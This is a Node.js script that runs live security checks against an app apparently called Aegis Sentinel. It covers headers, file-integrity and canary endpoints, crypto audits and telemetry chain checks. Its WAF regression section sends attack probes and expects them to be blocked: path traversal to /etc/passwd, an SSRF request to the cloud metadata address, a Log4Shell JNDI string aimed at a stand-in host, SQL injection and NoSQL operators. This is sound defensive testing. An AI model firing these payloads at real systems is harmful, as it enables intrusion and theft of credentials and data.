import assert from 'node:assert/strict';
import { spawn } from 'node:child_process';
import { setTimeout as delay } from 'node:timers/promises';
import path from 'node:path';

const args = process.argv.slice(2);
const shouldSpawn = args.includes('--spawn');
const urlArg = args.find((a) => a.startsWith('--url='));
const port = Number(process.env.VERIFY_PORT || 3199);
const baseUrl = urlArg ? urlArg.slice('--url='.length).replace(/\/+$/, '') : `http://127.0.0.1:${port}`;

async function waitForServer(targetUrl, timeoutMs = 20000) {
  const deadline = Date.now() + timeoutMs;
  while (Date.now() < deadline) {
    try {
      const res = await fetch(`${targetUrl}/api/health`, { cache: 'no-store' });
      if (res.ok) return;
    } catch {
      // Server still warming up
    }
    await delay(300);
  }
  throw new Error(`Timed out waiting for server at ${targetUrl}/api/health`);
}

async function runVerificationSuite(targetUrl) {
  console.log(`[verify-live] Running live security & telemetry checks against ${targetUrl}`);

  // 1. Frontend HTML shell & PWA Manifest/Service Worker check
  const htmlRes = await fetch(`${targetUrl}/`, { cache: 'no-store' });
  assert.equal(htmlRes.status, 200, 'Root path must return HTTP 200');
  const htmlBody = await htmlRes.text();
  assert.match(htmlBody, /Aegis Sentinel/i, 'Root HTML must serve Aegis Sentinel shell');

  const manifestRes = await fetch(`${targetUrl}/manifest.json`, { cache: 'no-store' });
  assert.equal(manifestRes.status, 200, '/manifest.json must return HTTP 200');
  const manifest = await manifestRes.json();
  assert.equal(manifest.display, 'standalone', 'PWA manifest display must be standalone');
  assert.ok(manifest.short_name && manifest.short_name.length <= 12, 'PWA manifest short_name must be <= 12 chars');
  assert.ok(Array.isArray(manifest.icons) && manifest.icons.length >= 2, 'PWA manifest must declare icons');

  if (shouldSpawn) {
    const swRes = await fetch(`${targetUrl}/sw.js`, { cache: 'no-store' });
    assert.equal(swRes.status, 200, 'Production build must serve /sw.js service worker');

    const initEventsRes = await fetch(`${targetUrl}/api/telemetry/events`, { cache: 'no-store' });
    assert.equal(initEventsRes.status, 200, '/api/telemetry/events must return HTTP 200');
    const initEventsData = await initEventsRes.json();
    const unmitigatedInit = (initEventsData.events || []).filter((e) => e.severity !== 'nominal');
    assert.equal(
      unmitigatedInit.length,
      0,
      `Clean boot telemetry must start with 0 unmitigated threats, found ${unmitigatedInit.length}`
    );
  } else {
    assert.equal(
      htmlBody.includes('vite-plugin-pwa:register-dev-sw'),
      false,
      'Dev HTML must not inject failing register-dev-sw HMR script'
    );
    const viteClientRes = await fetch(`${targetUrl}/@vite/client`, { cache: 'no-store' });
    if (viteClientRes.status === 200) {
      const viteClientCode = await viteClientRes.text();
      assert.equal(
        viteClientCode.includes('HMR WebSocket disabled via DISABLE_HMR=true') &&
          viteClientCode.includes('normalizeModuleRunnerTransport({'),
        false,
        '@vite/client disabled HMR stub must not wrap with normalizeModuleRunnerTransport (prevents SendBeforeConnectError)'
      );
    }
  }

  // 2. Security headers & health endpoint check
  const healthRes = await fetch(`${targetUrl}/api/health`, { cache: 'no-store' });
  assert.equal(healthRes.status, 200, '/api/health must return HTTP 200');
  assert.equal(
    healthRes.headers.get('x-content-type-options'),
    'nosniff',
    'Missing X-Content-Type-Options: nosniff header'
  );
  assert.equal(
    healthRes.headers.get('referrer-policy'),
    'strict-origin-when-cross-origin',
    'Missing Referrer-Policy header'
  );
  assert.equal(
    healthRes.headers.get('cross-origin-resource-policy'),
    'same-origin',
    'Missing Cross-Origin-Resource-Policy header'
  );

  assert.equal(
    healthRes.headers.get('cache-control'),
    'no-store, max-age=0',
    'API routes must enforce Cache-Control: no-store'
  );
  assert.ok(
    healthRes.headers.get('ratelimit-limit'),
    'API responses must include standard RateLimit-Limit header'
  );

  const health = await healthRes.json();
  assert.equal(health.status, 'nominal', 'Server health status must be nominal');
  assert.equal(health.fimStatus, 'VERIFIED', 'FIM baseline status must be VERIFIED');
  assert.equal(health.telemetryChainValid, true, 'Telemetry hash chain must be valid');
  console.log(
    `[verify-live] PASS /api/health (OpenSSL ${health.opensslVersion}, chainHead=${health.telemetryChainHead})`
  );

  // 3. Live overview metrics + 100% PQC + Bifrost + NIST FIPS 203/204/205 self-tests
  const ovRes = await fetch(`${targetUrl}/api/metrics/overview`, { cache: 'no-store' });
  assert.equal(ovRes.status, 200, '/api/metrics/overview must return HTTP 200');
  const overview = await ovRes.json();
  assert.equal(overview.fim.status, 'VERIFIED', 'Overview FIM must be VERIFIED');
  assert.equal(overview.bifrost.status, 'SEALED', 'Bifrost canary must initially be SEALED');
  assert.ok(overview.bifrost.shannonEntropy > 7.5, 'Bifrost canary Shannon entropy must exceed 7.5 bits/B');
  assert.equal(overview.cryptoAudit.pqcReadinessScore, 100, 'PQC SBOM readiness score must be 100%');
  assert.equal(
    overview.cryptoAudit.compliantComponents,
    overview.cryptoAudit.totalComponents,
    'All SBOM components must be quantum-safe compliant'
  );
  for (const [testName, passed] of Object.entries(overview.cryptoAudit.selfTests)) {
    assert.equal(passed, true, `Crypto self-test ${testName} must pass`);
  }
  assert.ok(
    Array.isArray(overview.cryptoAudit.pqcBenchmarks) && overview.cryptoAudit.pqcBenchmarks.length >= 5,
    'PQC benchmarks for FIPS 203/204/205 must be present'
  );
  assert.ok(Array.isArray(overview.sbomInventory) && overview.sbomInventory.length >= 6, 'SBOM inventory missing');
  console.log(
    `[verify-live] PASS /api/metrics/overview (PQC=${overview.cryptoAudit.pqcReadinessScore}%, FIM=${overview.fim.verifiedCount}/${overview.fim.totalFiles}, Entropy=${overview.bifrost.shannonEntropy})`
  );

  // 4. FIM verification check
  const fimRes = await fetch(`${targetUrl}/api/fim/verify`, { method: 'POST' });
  assert.equal(fimRes.status, 200, 'POST /api/fim/verify must return HTTP 200');
  const fimData = await fimRes.json();
  assert.equal(fimData.status, 'VERIFIED', 'FIM verification must return VERIFIED');
  assert.ok(fimData.bifrost?.fileName, 'FIM verification response must include Bifrost status');
  console.log(`[verify-live] PASS POST /api/fim/verify (${fimData.durationMs}ms)`);

  // 5. Bifrost decoy rotation check
  const rotateRes = await fetch(`${targetUrl}/api/fim/bifrost/rotate`, { method: 'POST' });
  assert.equal(rotateRes.status, 200, 'POST /api/fim/bifrost/rotate must return HTTP 200');
  const rotateData = await rotateRes.json();
  assert.equal(rotateData.success, true, 'Bifrost rotate must succeed');
  assert.ok(rotateData.bifrost.shannonEntropy > 7.5, 'Rotated canary must preserve high entropy');
  console.log(`[verify-live] PASS POST /api/fim/bifrost/rotate (${rotateData.bifrost.fileName})`);

  // 6. Bifrost non-system tamper detection & autonomous self-healing check
  const tamperRes = await fetch(`${targetUrl}/api/fim/bifrost/tamper-test`, { method: 'POST' });
  assert.equal(tamperRes.status, 200, 'POST /api/fim/bifrost/tamper-test must return HTTP 200');
  const tamperData = await tamperRes.json();
  assert.equal(tamperData.success, true);
  assert.equal(tamperData.tamperDetected, true, 'Tamper test must detect unauthorized modification');
  assert.equal(
    tamperData.bifrost.status,
    'TAMPER_DETECTED_AND_HEALED',
    'Bifrost must transition to TAMPER_DETECTED_AND_HEALED'
  );
  console.log(
    `[verify-live] PASS POST /api/fim/bifrost/tamper-test (healed in ${tamperData.bifrost.healLatencyMs}ms)`
  );

  // 7. Live Full PQC Crypto Self-Audit + Hardening Posture Check
  const cryptoRes = await fetch(`${targetUrl}/api/crypto/audit`, { method: 'POST' });
  assert.equal(cryptoRes.status, 200, 'POST /api/crypto/audit must return HTTP 200');
  const cryptoData = await cryptoRes.json();
  assert.equal(cryptoData.pqcReadinessScore, 100, 'Full crypto audit must report 100% PQC score');
  assert.ok(Object.values(cryptoData.selfTests).every(Boolean), 'All live PQC & AEAD self-tests must pass');
  console.log(`[verify-live] PASS POST /api/crypto/audit (${cryptoData.durationMs}ms, PQC=${cryptoData.pqcReadinessScore}%)`);

  const postureRes = await fetch(`${targetUrl}/api/security/hardening-posture`, { cache: 'no-store' });
  assert.equal(postureRes.status, 200, 'GET /api/security/hardening-posture must return HTTP 200');
  const posture = await postureRes.json();
  assert.equal(posture.cnsa2Compliant, true, 'CNSA 2.0 compliance must be true');
  assert.equal(posture.pqcSignatureValid, true, 'ML-DSA-65 chain-head attestation must verify');
  console.log(`[verify-live] PASS /api/security/hardening-posture (CNSA2=${posture.cnsa2Compliant}, WAF=${posture.wafRulesArmed.length} rules)`);

  // 8. WAF & Input Sanitization Adversarial Regression Suite
  const wafOperatorRes = await fetch(`${targetUrl}/api/telemetry/drill`, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({ drillType: 'pqc-sidechannel', nested: { $gt: '' } }),
  });
  assert.equal(wafOperatorRes.status, 400, 'WAF must block $-operator payloads');

  const wafDoubleEncodedRes = await fetch(`${targetUrl}/api/health?file=%252e%252e%252fetc%252fpasswd`);
  assert.equal(wafDoubleEncodedRes.status, 400, 'WAF must block double-encoded path traversal');

  const wafNullByteRes = await fetch(`${targetUrl}/api/health?q=test%00.bin`);
  assert.equal(wafNullByteRes.status, 400, 'WAF must block null-byte injection probes');

  const wafXssUriRes = await fetch(`${targetUrl}/api/health?next=javascript:alert(1)`);
  assert.equal(wafXssUriRes.status, 400, 'WAF must block javascript: URI scheme probes');

  const wafSsrfRes = await fetch(`${targetUrl}/api/health?target=http://169.254.169.254/latest/meta-data/`);
  assert.equal(wafSsrfRes.status, 400, 'WAF must block cloud metadata SSRF probes');

  const wafJndiRes = await fetch(`${targetUrl}/api/health?q=${encodeURIComponent('${jndi:ldap://evil.test/x}')}`);
  assert.equal(wafJndiRes.status, 400, 'WAF must block Log4Shell JNDI probes');

  const wafSqliRes = await fetch(`${targetUrl}/api/health?q=${encodeURIComponent('1 union select password from users')}`);
  assert.equal(wafSqliRes.status, 400, 'WAF must block SQLi union probes');

  const wafWrongCtRes = await fetch(`${targetUrl}/api/telemetry/drill`, {
    method: 'POST',
    headers: { 'Content-Type': 'text/plain' },
    body: 'drillType=pqc-sidechannel',
  });
  assert.equal(wafWrongCtRes.status, 415, 'Non-JSON POST payloads must be rejected with HTTP 415');

  const wafMalformedRes = await fetch(`${targetUrl}/api/telemetry/drill`, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: '{"broken": ',
  });
  assert.equal(wafMalformedRes.status, 400, 'Malformed JSON must safely return HTTP 400');

  const oversizedBody = JSON.stringify({ drillType: 'pqc-sidechannel', padding: 'A'.repeat(70_000) });
  const wafOversizeRes = await fetch(`${targetUrl}/api/telemetry/drill`, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: oversizedBody,
  });
  assert.equal(wafOversizeRes.status, 413, 'Payloads exceeding 64KB must return HTTP 413');
  console.log('[verify-live] PASS WAF suite (operator, traversal, null-byte, XSS, SSRF IMDS, JNDI, SQLi, 415 CT guard, malformed JSON, 64KB cap)');

  // 9. Allowlisted telemetry drill + Dual Hash & ML-DSA-65 chain verification
  const drillRes = await fetch(`${targetUrl}/api/telemetry/drill`, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({ drillType: 'pqc-sidechannel' }),
  });
  assert.equal(drillRes.status, 200, 'Allowlisted drill must succeed');

  const chainRes = await fetch(`${targetUrl}/api/telemetry/verify-chain`, { cache: 'no-store' });
  assert.equal(chainRes.status, 200, '/api/telemetry/verify-chain must return HTTP 200');
  const chainData = await chainRes.json();
  assert.equal(chainData.valid, true, 'Telemetry SHA-256/SHA3 + HMAC + ML-DSA-65 chain must verify cleanly');
  assert.equal(chainData.pqcSignatureValid, true, 'ML-DSA-65 chain-head signature must verify cleanly');
  assert.equal(chainData.pqcAlgorithm, 'FIPS-204 ML-DSA-65');
  assert.ok(chainData.verifiedCount >= 11, 'Verified telemetry count must reflect expanded baseline + runtime events');
  console.log(
    `[verify-live] PASS /api/telemetry/verify-chain (${chainData.verifiedCount} sealed records, ${chainData.pqcAlgorithm})`
  );
}

async function main() {
  let child = null;
  if (shouldSpawn) {
    const serverPath = path.resolve(import.meta.dirname, '..', 'server.ts');
    const tsxBin = path.resolve(
      import.meta.dirname,
      '..',
      'node_modules',
      '.bin',
      process.platform === 'win32' ? 'tsx.cmd' : 'tsx'
    );
    console.log(`[verify-live] Spawning Aegis Sentinel server on port ${port}...`);
    child = spawn(tsxBin, [serverPath], {
      env: {
        ...process.env,
        NODE_ENV: 'production',
        PORT: String(port),
      },
      stdio: ['ignore', 'pipe', 'pipe'],
    });
    child.stdout.on('data', (chunk) => {
      const text = chunk.toString().trim();
      if (text) console.log(`[server] ${text}`);
    });
    child.stderr.on('data', (chunk) => {
      const text = chunk.toString().trim();
      if (text) console.error(`[server:err] ${text}`);
    });
  }

  try {
    await waitForServer(baseUrl);
    await runVerificationSuite(baseUrl);
    console.log('[verify-live] ALL LIVE VERIFICATION CHECKS PASSED');
  } finally {
    if (child && !child.killed) {
      child.kill('SIGTERM');
    }
  }
}

main().catch((err) => {
  console.error('[verify-live] FAILED:', err);
  process.exit(1);
});
